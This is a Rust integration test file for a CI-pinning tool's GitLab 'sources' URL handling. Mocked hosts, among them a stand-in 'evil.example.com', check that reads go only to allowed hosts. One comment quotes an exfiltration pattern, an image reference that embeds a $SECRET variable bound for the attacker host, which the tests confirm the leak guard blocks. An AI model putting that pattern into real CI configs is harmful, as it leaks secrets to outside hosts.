//! V1e1b.T20–T23 (`docs/plans/v1e1b-sources-urls.md` §G.1, §G.2; S47 (a),
//! S3, S46, VD44, row 91): where a `sources` URL read goes. One wiremock
//! stands for every host: GitLab host `H` is served under `/gl/H`, registry
//! host `H` under `/h/H`, so the request log names the host each request
//! went to. Every run calls `assert_no_marker` (D502, §G.1b).
#![cfg(all(feature = "gitlab-ci", feature = "helm"))]

mod support;

use std::collections::BTreeMap;
use std::path::Path;

use pin_core::oci::manifest_digest;
use pin_core::run::ResolverEnv;
use pin_toolkit::{Process, execute};
use support::{Run, Scratch, assert_no_marker, ceiling, group, origin, write};
use wiremock::{Mock, MockServer, Request, Respond, ResponseTemplate};

/// The GitLab hosts the stub serves (`/gl/{host}`).
const GITLAB_HOSTS: [&str; 5] = [
    "gitlab.com",
    "gitlab.example.com",
    "other.example.com",
    "gitlab.other.example",
    "evil.example.com",
];

/// The registry hosts the stub serves (`/h/{host}`).
const REGISTRY_HOSTS: [&str; 3] = ["registry.example.com", "evil.example.com", "example.com"];

/// The run's primary GitLab host (`PIN_TOOLKIT_GITLAB_HOST`): the server the
/// run's own includes are read from.
const PRIMARY: &str = "gitlab.other.example";
/// The `sources` URL host of `teama/ci-lib` (its file host).
const FILE_HOST: &str = "gitlab.example.com";

const APP: &str = include_str!("fixtures/sources-a1-hosts/.gitlab-ci.yml");
const LIB: &str = include_str!("fixtures/sources-a1-hosts/gitlab/teama/ci-lib/templates/lib.yml");
const X: &str = include_str!("fixtures/sources-a1-hosts/gitlab/teama/shared/x.yml");

/// The component the followed lib names on another host (row 70, S47).
const NESTED: &str = "other.example.com/g/p/n@1.0";

/// A followed file the stub serves: (host, project, file, text).
type Served = (&'static str, &'static str, &'static str, &'static str);

/// The served files: `teama/ci-lib`'s lib on the file host only; `x.yml`
/// on every GitLab host, so a request to a wrong host would be answered.
fn served() -> Vec<Served> {
    let mut v = vec![(FILE_HOST, "teama/ci-lib", "templates/lib.yml", LIB)];
    for host in GITLAB_HOSTS {
        v.push((host, "teama/shared", "x.yml", X));
    }
    v
}

/// A 40-hex commit derived from `seed` (the tag lookups' answer).
fn hex40(seed: &str) -> String {
    let d = manifest_digest(seed.as_bytes());
    d.strip_prefix("sha256:").unwrap()[..40].to_string()
}

/// The stub: registries answer a digest per manifest; GitLab answers a
/// served file and 404 for everything else.
struct Stub(Vec<Served>);

impl Respond for Stub {
    fn respond(&self, req: &Request) -> ResponseTemplate {
        let path = req.url.path();
        if let Some(rest) = path.strip_prefix("/h/") {
            return match rest.split_once("/manifests/") {
                Some(_) => ResponseTemplate::new(200)
                    .insert_header("docker-content-digest", manifest_digest(rest.as_bytes())),
                None => ResponseTemplate::new(404),
            };
        }
        let Some((host, api)) = path.strip_prefix("/gl/").and_then(|r| r.split_once('/')) else {
            return ResponseTemplate::new(404);
        };
        if let Some((project, tag)) = api
            .strip_prefix("projects/")
            .and_then(|r| r.split_once("/repository/tags/"))
        {
            let commit = hex40(&format!("{}@{tag}", project.replace("%2F", "/")));
            let body = serde_json::json!({ "commit": { "id": commit } });
            return ResponseTemplate::new(200).set_body_json(body);
        }
        let file = api
            .strip_prefix("projects/")
            .and_then(|r| r.strip_suffix("/raw"))
            .and_then(|r| r.split_once("/repository/files/"))
            .and_then(|(project, file)| {
                let (project, file) = (project.replace("%2F", "/"), file.replace("%2F", "/"));
                self.0
                    .iter()
                    .find(|s| s.0 == host && s.1 == project && s.2 == file)
            });
        match file {
            Some(s) => ResponseTemplate::new(200).set_body_string(s.3),
            None => ResponseTemplate::new(404),
        }
    }
}

/// One request the stub saw.
#[derive(Clone, Debug)]
struct Seen {
    /// `METHOD path` (query left out).
    line: String,
}

/// A scene: a scratch folder holding the project `app` and the global
/// config (`xdg`), the state (`state`) and HOME (`home`).
struct Scene {
    dir: Scratch,
}

impl Scene {
    fn new(name: &str) -> Self {
        Self {
            dir: Scratch(group(&format!("sources-hosts-{name}"))),
        }
    }

    fn app(&self) -> std::path::PathBuf {
        self.dir.join("app")
    }

    /// The fixture `sources-url` with `repo` as its `.pin-toolkit.toml` and
    /// `global` as the global config; the origin is the primary's.
    fn url(name: &str, repo: &str, global: &str) -> Self {
        Self::with(name, APP, repo, global)
    }

    /// [`Scene::url`] with `app` as the run file.
    fn with(name: &str, app: &str, repo: &str, global: &str) -> Self {
        Self::at(name, app, repo, global, PRIMARY)
    }

    /// [`Scene::with`] with the origin on `host`.
    fn at(name: &str, app: &str, repo: &str, global: &str, host: &str) -> Self {
        let s = Self::new(name);
        write(&s.app(), ".gitlab-ci.yml", app);
        write(&s.app(), ".pin-toolkit.toml", repo);
        std::fs::create_dir_all(s.app().join(".git")).unwrap();
        origin(&s.app(), &format!("https://{host}/group/app.git"));
        write(
            &s.dir,
            "xdg/pin-toolkit/config.toml",
            &format!("version = 1\n{global}"),
        );
        s
    }
}

/// Extra env pairs and argv of a run.
#[derive(Default)]
struct Opts<'a> {
    argv: &'a [&'a str],
    /// The run's primary GitLab host (`PIN_TOOLKIT_GITLAB_HOST`); `PRIMARY` if none.
    primary: Option<&'a str>,
    /// More GitLab hosts the stub serves (and logs) under `/gl/{host}`, so a
    /// request to one shows in the log instead of reaching the network
    /// (the role of `StubOpts.gitlab`, `support/mod.rs`; L4).
    extra: &'a [&'a str],
}

/// A run and every request the stub saw.
struct Ran {
    run: Run,
    seen: Vec<Seen>,
}

impl Ran {
    /// The sorted `METHOD path` lines of `host`'s requests (GitLab or
    /// registry).
    fn at(&self, host: &str) -> Vec<String> {
        let (gl, reg) = (format!(" /gl/{host}/"), format!(" /h/{host}/"));
        let mut v: Vec<String> = (self.seen.iter())
            .filter(|s| s.line.contains(&gl) || s.line.contains(&reg))
            .map(|s| s.line.clone())
            .collect();
        v.sort();
        v
    }

    /// The Files API reads sent to GitLab host `host`.
    fn files_api(&self, host: &str) -> Vec<String> {
        let at = format!(" /gl/{host}/");
        let mut v: Vec<String> = (self.seen.iter())
            .filter(|s| s.line.contains(&at) && s.line.contains("/repository/files/"))
            .map(|s| s.line.clone())
            .collect();
        v.sort();
        v
    }

    /// Every Files API read the stub saw, whatever the host.
    fn all_files_api(&self) -> Vec<String> {
        let mut v: Vec<String> = (self.seen.iter())
            .filter(|s| s.line.contains("/repository/files/"))
            .map(|s| s.line.clone())
            .collect();
        v.sort();
        v
    }

    fn stdout(&self) -> &str {
        &self.run.out.stdout
    }

    fn stderr(&self) -> &str {
        &self.run.out.stderr
    }
}

/// Runs `pin-toolkit {argv}` in the scene's `app` against the stub, with
/// HOME and the XDG dirs in the scene and the primary from the env; asserts
/// no marker.
async fn run(s: &Scene, served: Vec<Served>, o: Opts<'_>) -> Ran {
    let server = MockServer::start().await;
    Mock::given(wiremock::matchers::any())
        .respond_with(Stub(served))
        .mount(&server)
        .await;
    let uri = server.uri();
    let extra: Vec<&str> = o.extra.to_vec();
    let tune = {
        let uri = uri.clone();
        move |env: &mut ResolverEnv| {
            for host in REGISTRY_HOSTS {
                let base = format!("{uri}/h/{host}");
                env.base_urls.registry.insert(host.to_string(), base);
            }
            env.base_urls.hub = Some(format!("{uri}/hub"));
            for host in GITLAB_HOSTS.iter().chain(extra.iter()) {
                let base = format!("{uri}/gl/{host}");
                env.base_urls.gitlab.insert(host.to_string(), base);
            }
        }
    };
    let at = |rel: &str| s.dir.join(rel).display().to_string();
    let mut env: BTreeMap<String, String> = BTreeMap::new();
    env.insert("HOME".into(), at("home"));
    env.insert("XDG_CONFIG_HOME".into(), at("xdg"));
    env.insert("XDG_STATE_HOME".into(), at("state"));
    env.insert(
        "PIN_TOOLKIT_GITLAB_HOST".into(),
        o.primary.unwrap_or(PRIMARY).into(),
    );
    let mut args = vec!["pin-toolkit".into()];
    args.extend(o.argv.iter().map(std::ffi::OsString::from));
    let p = Process {
        args,
        env,
        cwd: s.app(),
        git_ceiling: Some(ceiling()),
        owner_check: None,
        terminal: None,
        store_dir: None,
    };
    let out = execute(p, tune).await;
    let received = server.received_requests().await.unwrap();
    let mut requests: Vec<String> = (received.iter())
        .map(|r| format!("{} {}", r.method, r.url.path()))
        .collect();
    requests.sort();
    let mut files = BTreeMap::new();
    collect(&s.dir, &s.dir, &mut files);
    let run = Run {
        out,
        requests,
        files_api: Vec::new(),
        files,
    };
    assert_no_marker(&run);
    let seen = (received.iter())
        .map(|r| Seen {
            line: format!("{} {}", r.method, r.url.path()),
        })
        .collect();
    Ran { run, seen }
}

/// Every file below `dir` (`.git` left out): relative path → text.
fn collect(base: &Path, dir: &Path, into: &mut BTreeMap<String, String>) {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for e in entries {
        let p = e.unwrap().path();
        if p.is_dir() {
            if p.file_name().is_some_and(|n| n != ".git") {
                collect(base, &p, into);
            }
        } else {
            let rel = p.strip_prefix(base).unwrap().display().to_string();
            let text = String::from_utf8_lossy(&std::fs::read(&p).unwrap()).into();
            into.insert(rel, text);
        }
    }
}

/// The lines of `stderr` holding `needle`.
fn lines_with(stderr: &str, needle: &str) -> Vec<String> {
    (stderr.lines())
        .filter(|l| l.contains(needle))
        .map(str::to_string)
        .collect()
}

/// The `repo` text with the repository's `sources` table and hosts.
fn repo_with(hosts: &str, sources: &str) -> String {
    format!(
        "version = 1\n[plugins.gitlab-ci]\ngitlab-hosts = [{hosts}]\n\
         [plugins.gitlab-ci.sources]\n\"teama/ci-lib\" = \"https://{FILE_HOST}/teama/ci-lib\"\n{sources}"
    )
}

/// The GitLab host block that lets the global config read from `host`.
fn host_on(host: &str) -> String {
    format!("[hosts.\"{host}\"]\nkind = \"gitlab\"\nremote-reads = true\n")
}

/// The Files API read of `project` / `file` (both as in the request path)
/// on GitLab host `host`.
fn read_of(host: &str, project: &str, file: &str) -> String {
    format!(
        "GET /gl/{host}/projects/{}/repository/files/{}/raw",
        project.replace('/', "%2F"),
        file.replace('/', "%2F")
    )
}

/// The lib's own read on the file host, and `x.yml` (nested) on `host`.
fn lib_read() -> String {
    read_of(FILE_HOST, "teama/ci-lib", "templates/lib.yml")
}

const BOTH: [&str; 4] = ["-v", "--check", "--api-sources", "--api-includes"];

/// The GitLab host block that stops the global config reading from `host`
/// (the primary is allowed by default, else).
fn host_off(host: &str) -> String {
    format!("[hosts.\"{host}\"]\nkind = \"gitlab\"\nremote-reads = false\n")
}

// ---------------------------------------------------------------------------
// T20: S47 (a), row 73 (D575)
// ---------------------------------------------------------------------------

/// The entry for `teama/shared` at `evil.example.com`.
const EVIL_SHARED: &str = "\"teama/shared\" = \"https://evil.example.com/teama/shared\"\n";

/// S47 (a), row 73: the repository maps `teama/shared` to
/// `evil.example.com`, which the repository's `gitlab-hosts` and the global
/// config both allow (so only row 73, not the host test, keeps it out). The
/// lib `teama/ci-lib` (read through its URL entry) names `teama/shared`
/// itself: that nested include goes to its file host only; the `evil` stub
/// logs nothing, and the lib's `SHARED_TAG` reaches the run's image.
#[tokio::test]
async fn s47a_repo_url_not_applied_nested() {
    let repo = repo_with("\"gitlab.example.com\", \"evil.example.com\"", EVIL_SHARED);
    let global = format!("{}{}", host_on(FILE_HOST), host_on("evil.example.com"));
    let s = Scene::url("s47a-repo", &repo, &global);
    let r = run(
        &s,
        served(),
        Opts {
            argv: &BOTH,
            ..Opts::default()
        },
    )
    .await;
    let x = read_of(FILE_HOST, "teama/shared", "x.yml");
    assert_eq!(r.all_files_api(), [lib_read(), x], "{:?}", r.seen);
    assert_eq!(r.at("evil.example.com"), Vec::<String>::new());
    only_component_warning(&r);
}

/// The only warning of the S47 scenes: the lib's nested component on
/// another host is unreadable (VD59); the nested `teama/shared` is read.
fn only_component_warning(r: &Ran) {
    let why = format!(
        "include {NESTED} could not be read (its host is not the host of the file that names it)"
    );
    assert_eq!(
        lines_with(r.stderr(), "warning: "),
        [format!("pin-toolkit: warning: {why}")],
        "{}",
        r.stderr()
    );
}

/// S47 (a), the global side: the same entry in the global config (trusted
/// slot, `evil.example.com` allowed) serves the nested `teama/shared`: one
/// request to `evil.example.com`, none for it on the file host.
#[tokio::test]
async fn s47a_global_entry_applied() {
    let repo = repo_with("\"gitlab.example.com\", \"evil.example.com\"", "");
    let global = format!(
        "{}{}[plugins.gitlab-ci.sources]\n\"teama/ci-lib\" = \"https://{FILE_HOST}/teama/ci-lib\"\n{EVIL_SHARED}",
        host_on(FILE_HOST),
        host_on("evil.example.com"),
    );
    let s = Scene::url("s47a-global", &repo, &global);
    let r = run(
        &s,
        served(),
        Opts {
            argv: &BOTH,
            ..Opts::default()
        },
    )
    .await;
    let x = read_of("evil.example.com", "teama/shared", "x.yml");
    assert_eq!(r.all_files_api(), [x.clone(), lib_read()], "{:?}", r.seen);
    assert_eq!(r.files_api("evil.example.com"), [x]);
    only_component_warning(&r);
}

// ---------------------------------------------------------------------------
// T21: VD44 (S3)
// ---------------------------------------------------------------------------

/// A GitLab host outside the resolve set (not the primary, not in
/// `gitlab-hosts`); the stub serves and logs it (`Opts.extra`).
const UNKNOWN: &str = "unknown.example.org";

/// The scene of VD44: the repository maps `teama/ci-lib` to a project on
/// [`UNKNOWN`], which the global config allows (so only the resolve set,
/// not the host test, can keep it out); the stub serves the lib there too.
fn unknown_scene(name: &str) -> (Scene, Vec<Served>) {
    let repo = format!(
        "version = 1\n[plugins.gitlab-ci]\ngitlab-hosts = [\"{FILE_HOST}\"]\n\
         [plugins.gitlab-ci.sources]\n\"teama/ci-lib\" = \"https://{UNKNOWN}/teama/ci-lib\"\n"
    );
    let mut files = served();
    files.push((UNKNOWN, "teama/ci-lib", "templates/lib.yml", LIB));
    (Scene::url(name, &repo, &host_on(UNKNOWN)), files)
}

/// VD44 (S3): `--api-sources`: a `sources` URL whose host is outside the
/// resolve set makes the include unreadable, with no fallback: the
/// `host not enabled` text, one `follow` warning, no request for it to any
/// host (the unknown host is served and logged, so a wrong request shows),
/// and the pipeline's use skipped with the same text.
#[tokio::test]
async fn vd44_url_host_outside_resolve_set() {
    let (s, files) = unknown_scene("vd44");
    let argv = ["-v", "--check", "--api-sources"];
    let r = run(
        &s,
        files,
        Opts {
            argv: &argv,
            extra: &[UNKNOWN],
            ..Opts::default()
        },
    )
    .await;
    assert_eq!(r.at(UNKNOWN), Vec::<String>::new(), "{:?}", r.seen);
    assert_eq!(r.all_files_api(), Vec::<String>::new(), "{:?}", r.seen);
    let why = format!(
        "include teama/ci-lib@v1.0:templates/lib.yml could not be read \
         (sources entry teama/ci-lib (repository config): host not enabled: {UNKNOWN})"
    );
    assert_eq!(
        lines_with(r.stderr(), "warning: "),
        [format!("pin-toolkit: warning: {why}")],
        "{}",
        r.stderr()
    );
    let value = "registry.example.com/teama/app:$SHARED_TAG";
    let row =
        format!(".gitlab-ci.yml:6  gitlab-ci:image  skipped ({why})  {value} -> -  # {value}\n");
    assert!(r.stdout().contains(&row), "{row}\n{}", r.stdout());
}

/// VD44, the switch off (default): the entry is not used, whatever its
/// host: the `api-sources = false` note, no warning, no request to the
/// unknown host or any Files API read.
#[tokio::test]
async fn vd44_switch_off_note_only() {
    let (s, files) = unknown_scene("vd44-off");
    let r = run(
        &s,
        files,
        Opts {
            argv: &["-v", "--check"],
            extra: &[UNKNOWN],
            ..Opts::default()
        },
    )
    .await;
    assert_eq!(r.at(UNKNOWN), Vec::<String>::new(), "{:?}", r.seen);
    assert_eq!(r.all_files_api(), Vec::<String>::new(), "{:?}", r.seen);
    let note = "pin-toolkit: note: sources entry teama/ci-lib (repository config) is not used (api-sources = false)";
    assert_eq!(
        lines_with(r.stderr(), "sources entry"),
        [note],
        "{}",
        r.stderr()
    );
    assert_eq!(lines_with(r.stderr(), "warning: "), Vec::<String>::new());
    assert!(!r.stderr().contains(UNKNOWN), "{}", r.stderr());
}

// ---------------------------------------------------------------------------
// T22: row 91 and S69's `api-sources` host test (S3, D576)
// ---------------------------------------------------------------------------

/// The scene of the host tests: the repository maps `teama/ci-lib` to
/// `url` (its host is in `gitlab-hosts`), the lib is served on the file
/// host and on the primary, and `global` is the global config.
fn url_scene(name: &str, url: &str, global: &str) -> (Scene, Vec<Served>) {
    let repo = format!(
        "version = 1\n[plugins.gitlab-ci]\ngitlab-hosts = [\"{FILE_HOST}\"]\n\
         [plugins.gitlab-ci.sources]\n\"teama/ci-lib\" = \"{url}\"\n"
    );
    let mut files = served();
    files.push((PRIMARY, "teama/ci-lib", "templates/lib.yml", LIB));
    (Scene::url(name, &repo, global), files)
}

/// The note `sources entry teama/ci-lib (repository config) is not used
/// (<why>)` as a `-v` line.
fn not_used_note(why: &str) -> String {
    format!("pin-toolkit: note: sources entry teama/ci-lib (repository config) is not used ({why})")
}

/// The URL of the file host's `teama/ci-lib`.
fn file_host_url() -> String {
    format!("https://{FILE_HOST}/teama/ci-lib")
}

/// S69, row 91 (S3): the URL's host is in the resolve set but the global
/// config does not allow reads from it: the entry is passed over with the
/// note `remote reads to <h> are not allowed` (no request to that host);
/// the include goes to the next source by `api-includes`: with it, to the
/// primary (allowed); without it, not read (row 82); with it but the
/// primary not allowed either, not read (row 91).
#[tokio::test]
async fn s69_sources_url_host_not_allowed() {
    let note = not_used_note(&format!("remote reads to {FILE_HOST} are not allowed"));
    let lib = "teama/ci-lib@v1.0:templates/lib.yml";
    let primary_lib = read_of(PRIMARY, "teama/ci-lib", "templates/lib.yml");
    let cases: [(&str, &[&str], String, &str); 3] = [
        ("includes", &BOTH, String::new(), "read from the primary"),
        (
            "sources",
            &BOTH[..3],
            String::new(),
            "not read (no local copy; api-includes = false)",
        ),
        (
            "none",
            &BOTH,
            host_off(PRIMARY),
            &format!("not read (no local copy; remote reads to {PRIMARY} are not allowed)"),
        ),
    ];
    for (name, argv, global, then) in cases {
        let (s, files) = url_scene(&format!("s69-na-{name}"), &file_host_url(), &global);
        let r = run(
            &s,
            files,
            Opts {
                argv,
                ..Opts::default()
            },
        )
        .await;
        let what = format!("{name}: {}", r.stderr());
        assert_eq!(r.files_api(FILE_HOST), Vec::<String>::new(), "{what}");
        assert_eq!(
            lines_with(r.stderr(), "sources entry"),
            std::slice::from_ref(&note),
            "{what}"
        );
        if then == "read from the primary" {
            assert!(r.files_api(PRIMARY).contains(&primary_lib), "{what}");
        } else {
            assert_eq!(r.all_files_api(), Vec::<String>::new(), "{what}");
            let off = format!("include {lib} is {then}");
            assert!(r.stderr().contains(&off), "{what}");
        }
    }
}

/// S69 (S3): the host test is the URL host's, not the include host's: the
/// URL host is allowed and the include host (the primary) is not, and the
/// include is read through the URL (no passed-over note, no request to the
/// primary).
#[tokio::test]
async fn s69_sources_url_host_tested() {
    let (s, files) = url_scene(
        "s69-tested",
        &file_host_url(),
        &format!("{}{}", host_on(FILE_HOST), host_off(PRIMARY)),
    );
    let r = run(
        &s,
        files,
        Opts {
            argv: &BOTH,
            ..Opts::default()
        },
    )
    .await;
    let x = read_of(FILE_HOST, "teama/shared", "x.yml");
    assert_eq!(r.files_api(FILE_HOST), [lib_read(), x], "{}", r.stderr());
    assert_eq!(r.files_api(PRIMARY), Vec::<String>::new(), "{:?}", r.seen);
    assert_eq!(
        lines_with(r.stderr(), "sources entry"),
        Vec::<String>::new()
    );
}

/// Row 91, VD74 (D576): the URL's project is outside its host's
/// `remote-read-paths`: the entry is passed over with a note that names
/// the entry only (no host, no path of the URL), and the include goes to
/// the primary. The control: a prefix covering the project reads the URL.
#[tokio::test]
async fn row91_sources_prefix() {
    let url = format!("https://{FILE_HOST}/jdoe-private/ci-lib");
    let paths = |p: &str| format!("{}remote-read-paths = [\"{p}\"]\n", host_on(FILE_HOST));
    let (s, files) = url_scene("row91-outside", &url, &paths("teama"));
    let r = run(
        &s,
        files,
        Opts {
            argv: &BOTH,
            ..Opts::default()
        },
    )
    .await;
    let why = "the URL's project is outside the host's remote-read-paths";
    assert_eq!(
        lines_with(r.stderr(), "sources entry"),
        [not_used_note(why)],
        "{}",
        r.stderr()
    );
    assert_eq!(r.files_api(FILE_HOST), Vec::<String>::new(), "{:?}", r.seen);
    assert!(
        r.files_api(PRIMARY)
            .contains(&read_of(PRIMARY, "teama/ci-lib", "templates/lib.yml"))
    );
    for url_part in [FILE_HOST, "jdoe"] {
        assert!(!r.stderr().contains(url_part), "{url_part}: {}", r.stderr());
    }
    // The control: the prefix covers the URL's project.
    let mut files = served();
    files.push((FILE_HOST, "jdoe-private/ci-lib", "templates/lib.yml", LIB));
    let (s, _) = url_scene("row91-inside", &url, &paths("jdoe-private"));
    let r = run(
        &s,
        files,
        Opts {
            argv: &BOTH,
            ..Opts::default()
        },
    )
    .await;
    let read = read_of(FILE_HOST, "jdoe-private/ci-lib", "templates/lib.yml");
    assert!(r.files_api(FILE_HOST).contains(&read), "{:?}", r.seen);
    assert_eq!(
        lines_with(r.stderr(), "sources entry"),
        Vec::<String>::new()
    );
}

/// The spellings of the URL host (§F.7, T13), as written in the config:
/// the first three fold to the `host_key` form `gitlab.example.com`; a
/// trailing dot, with or without the port, is a config error.
const SPELLINGS: [(&str, bool); 5] = [
    ("GitLab.Example.com", true),
    ("gitlab.example.com:443", true),
    ("gitlab.example.com:0443", true),
    ("gitlab.example.com.", false),
    ("gitlab.example.com.:443", false),
];

/// S3 (D512, T13): a URL host is compared in `host_key` form. Each
/// accepted spelling makes one request to the file host and, when the host
/// is not allowed, a note printing the `host_key` form (never the
/// spelling); each refused one is the config error (exit 2, no request,
/// the value not echoed).
#[tokio::test]
async fn sources_host_spellings_normalised() {
    for (spelling, accepted) in SPELLINGS {
        let url = format!("https://{spelling}/teama/ci-lib");
        let (s, files) = url_scene("spell", &url, &host_on(FILE_HOST));
        let opts = || Opts {
            argv: &BOTH,
            ..Opts::default()
        };
        let r = run(&s, files, opts()).await;
        let x = read_of(FILE_HOST, "teama/shared", "x.yml");
        let (s_off, files) = url_scene("spell-off", &url, "");
        let off = run(&s_off, files, opts()).await;
        if accepted {
            assert_eq!(
                r.all_files_api(),
                [lib_read(), x],
                "{spelling}: {:?}",
                r.seen
            );
            let note = not_used_note(&format!("remote reads to {FILE_HOST} are not allowed"));
            assert_eq!(
                lines_with(off.stderr(), "sources entry"),
                [note],
                "{spelling}: {}",
                off.stderr()
            );
            assert_eq!(off.files_api(FILE_HOST), Vec::<String>::new(), "{spelling}");
            continue;
        }
        for r in [&r, &off] {
            assert_eq!(r.run.out.code, 2, "{spelling}: {}", r.stderr());
            assert_eq!(r.all_files_api(), Vec::<String>::new(), "{spelling}");
            let err = "pin-toolkit: .pin-toolkit.toml: plugins.gitlab-ci.sources.\"teama/ci-lib\": \
                       a sources URL has an invalid host";
            assert!(r.stderr().contains(err), "{spelling}: {}", r.stderr());
            assert!(!r.stderr().contains(spelling), "{spelling}: {}", r.stderr());
        }
    }
}

// ---------------------------------------------------------------------------
// T23: S46, the `sources` half (D511)
// ---------------------------------------------------------------------------

/// The `exfil-derived-path` variant: a project include of `teama/ci-lib`
/// (read through the repository's URL entry), whose `SECRET` the run's
/// `image: evil.example.com/a/p:$SECRET-1` would send to `evil.example.com`,
/// the origin and a host only `gitlab-hosts` adds.
const EXFIL_APP: &str = include_str!("fixtures/sources-a1-exfil-path/.gitlab-ci.yml");
const EXFIL_REPO: &str = include_str!("fixtures/sources-a1-exfil-path/.pin-toolkit.toml");
const EXFIL_VARS: &str =
    include_str!("fixtures/sources-a1-exfil-path/gitlab/teama/ci-lib/templates/vars.yml");

/// The exfil scene: origin `evil.example.com/a/p`, the primary is the file
/// host `gitlab.example.com`; the vars file is served on the file host.
fn exfil_scene(name: &str) -> (Scene, Vec<Served>) {
    let s = Scene::at(name, EXFIL_APP, EXFIL_REPO, "", "evil.example.com");
    let mut files = served();
    files.push((FILE_HOST, "teama/ci-lib", "templates/vars.yml", EXFIL_VARS));
    (s, files)
}

/// S46 (sources half): `--api-sources --api-includes --own-path-api`: the
/// include is read through the URL entry, and no request reaches
/// `evil.example.com` (no projects API call, no registry request): its
/// path is not derived through the API (it is neither the primary nor
/// bound), and the use carries the leak-guard text.
#[tokio::test]
async fn s46_sources_no_request_to_evil() {
    let (s, files) = exfil_scene("s46");
    let argv = [
        "-v",
        "--check",
        "--api-sources",
        "--api-includes",
        "--own-path-api",
    ];
    let r = run(
        &s,
        files,
        Opts {
            argv: &argv,
            primary: Some(FILE_HOST),
            ..Opts::default()
        },
    )
    .await;
    assert_eq!(
        r.at("evil.example.com"),
        Vec::<String>::new(),
        "{:?}",
        r.seen
    );
    let vars = read_of(FILE_HOST, "teama/ci-lib", "templates/vars.yml");
    assert_eq!(r.all_files_api(), [vars], "{:?}", r.seen);
    let reason = "text from teama/ci-lib@main:templates/vars.yml would be sent to evil.example.com, which is not a trusted registry (leak guard; allow with trusted-registries, or send-followed-text to send anyway)";
    assert!(
        r.stdout().contains(&format!("skipped ({reason})")),
        "{}",
        r.stdout()
    );
    let own = "own registry path of . unknown (evil.example.com is not the primary GitLab host or bound in the global [hosts])";
    assert!(r.stderr().contains(own), "{}", r.stderr());
}

/// S46 default: without the switches, nothing is read, so no request
/// reaches `evil.example.com` either (`--own-path-api` alone does not
/// derive through an origin that is neither the primary nor bound).
#[tokio::test]
async fn s46_sources_default_no_request() {
    let (s, files) = exfil_scene("s46-default");
    let r = run(
        &s,
        files,
        Opts {
            argv: &["-v", "--check", "--own-path-api"],
            primary: Some(FILE_HOST),
            ..Opts::default()
        },
    )
    .await;
    assert_eq!(
        r.at("evil.example.com"),
        Vec::<String>::new(),
        "{:?}",
        r.seen
    );
    assert_eq!(r.all_files_api(), Vec::<String>::new(), "{:?}", r.seen);
    let off = "include teama/ci-lib@main:templates/vars.yml is not read (no local copy; api-includes = false)";
    assert!(
        r.stdout().contains(&format!("skipped ({off})")),
        "{}",
        r.stdout()
    );
    assert!(
        r.stderr().contains(&not_used_note("api-sources = false")),
        "{}",
        r.stderr()
    );
    assert_eq!(lines_with(r.stderr(), "warning: "), Vec::<String>::new());
}
